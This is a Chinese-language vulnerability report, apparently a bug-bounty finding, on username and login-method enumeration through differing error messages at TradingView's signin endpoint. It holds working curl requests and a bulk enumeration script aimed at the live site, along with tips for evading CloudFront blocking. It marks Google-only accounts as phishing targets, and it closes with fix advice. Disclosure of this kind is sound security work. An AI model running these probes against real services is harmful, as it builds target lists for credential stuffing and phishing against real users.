# TradingView 登录接口账号存在性与登录方式枚举（CWE-204 观察到的差异响应）

## 0. 前置条件
- 未认证即可，不需要任何账号/Cookie/Token。
- 出口 IP 未被 CloudFront 对 `/accounts/*` 的路径级规则拦截（被拦时返回 `403` + 919B + `Request blocked.`，`Server: CloudFront`；换出口或冷却约 20s 后可恢复；亦可用百分号编码变形 `/accounts/%73ignin/` 试绕过，参见 KB id=507）。
- 请求间隔 ≥5s；高频会进入 `recaptcha_required` 风控态。

## 1. 请求形状
```
POST /accounts/signin/ HTTP/1.1
Host: www.tradingview.com
Content-Type: application/x-www-form-urlencoded
Origin: https://www.tradingview.com
Referer: https://www.tradingview.com/accounts/signin/

username=<NAME>&password=<WRONG_PASS>&remember=on
```
注意：**必须带尾斜杠**，无尾斜杠会 301。响应恒为 HTTP 200 + `application/json`，结构固定
`{"error":"<文案>","code":"invalid_credentials"}`。

## 2. 三档文案（判定表）

| 账号状态 | error 文案 | 判读 |
|---|---|---|
| 不存在 | `Invalid username or password` | 用户名无效 |
| 存在且有口令 | `Invalid password. If you've forgot your password, try using the Log in with Google button.` | 存在，可做口令尝试 |
| 存在但为 Google-only | `This account appears to be a Google Account without a password. Try using the Log in with Google button.` | 存在，无口令面（钓鱼/社工优先） |

## 3. 复现命令

不存在（阴性基线）：
```bash
curl -sk -X POST https://www.tradingview.com/accounts/signin/ \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://www.tradingview.com' \
  -H 'Referer: https://www.tradingview.com/accounts/signin/' \
  --data 'username=zzqq_rand_20261105&password=WrongPassAAA1&remember=on'
# 200 {"error":"Invalid username or password","code":"invalid_credentials"}
```

存在 + 有口令：
```bash
curl -sk -X POST https://www.tradingview.com/accounts/signin/ \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=TradingView&password=NotARealPass123&remember=on'
# 200 {"error":"Invalid password. If you've forgot your password, try using the Log in with Google button.","code":"invalid_credentials"}
```

存在 + Google-only：
```bash
curl -sk -X POST https://www.tradingview.com/accounts/signin/ \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=admin&password=WrongPassAAA1&remember=on'
# 200 {"error":"This account appears to be a Google Account without a password. Try using the Log in with Google button.","code":"invalid_credentials"}
```

存在性交叉旁证（公开主页）：
```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://www.tradingview.com/u/admin/          # 200
curl -sk -o /dev/null -w '%{http_code}\n' https://www.tradingview.com/u/TradingView/    # 200
curl -sk -o /dev/null -w '%{http_code}\n' https://www.tradingview.com/u/zzqq_rand_20261105/  # 404
```

## 4. 批量枚举脚本骨架（限速 5s，每个名字只打一次）
```python
import json, time, requests

S = requests.Session()
S.trust_env = False
S.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "https://www.tradingview.com",
    "Referer": "https://www.tradingview.com/accounts/signin/",
})

def probe(name):
    r = S.post("https://www.tradingview.com/accounts/signin/",
               data={"username": name, "password": "WrongPassAAA1", "remember": "on"},
               timeout=15, verify=False)
    if r.status_code == 403 and "Request blocked" in r.text:
        return "BLOCKED"
    try:
        e = json.loads(r.text).get("error", "")
    except Exception:
        return "UNKNOWN:%s:%dB" % (r.status_code, len(r.content))
    if "without a password" in e:
        return "EXISTS_GOOGLE_ONLY"
    if e.startswith("Invalid password"):
        return "EXISTS_PASSWORD"
    if e == "Invalid username or password":
        return "NOT_EXIST"
    return "UNKNOWN:" + e

for n in open("names.txt", encoding="utf-8"):
    n = n.strip()
    if n:
        print(n, probe(n), flush=True)
        time.sleep(5)
```

## 5. 判据与失败排查
- 判据只有 `error` 文案三档；`code` 恒为 `invalid_credentials`，**不能**用 code / 状态码 / 长度区分。
- 返回 `403` + 919B + `Request blocked.` ⇒ CloudFront 边缘规则拦截，不是账号状态；换出口/冷却/试百分号编码路径。
- 返回 `301` ⇒ 请求路径缺尾斜杠。
- 返回 `recaptcha_required` 相关错误 ⇒ 频率过高，停手冷却。
- 返回 HTML（~156KB）⇒ 缺 Origin/Referer 触发 CSRF/clearance 闸，不是应用层响应。

## 6. 边界（为什么只算低危）
- 产出上限为「用户名是否存在 + 是否 Google-only」的布尔值；响应中不含 phone / email / maskedPhone / userId / 会话或令牌（逐字段核对）。
- 与「批量获取全部用户手机号」无数据通路；仅可作为撞库、口令喷洒、钓鱼名单的输入。
- 对真实账号做口令尝试有风控与锁号风险，别把它当口令爆破面。

## 7. 修复建议
1. 三状态统一返回 `Invalid username or password`，不区分存在性与登录方式。
2. 对 IP/用户名/会话维度做失败计数与限速（当前该路径未见 429）。
3. 保持状态码、响应长度、时延恒定，消除侧信道差异。
4. Google-only 引导信息改为用户主动输入邮箱后邮件下发，不在登录响应中回显。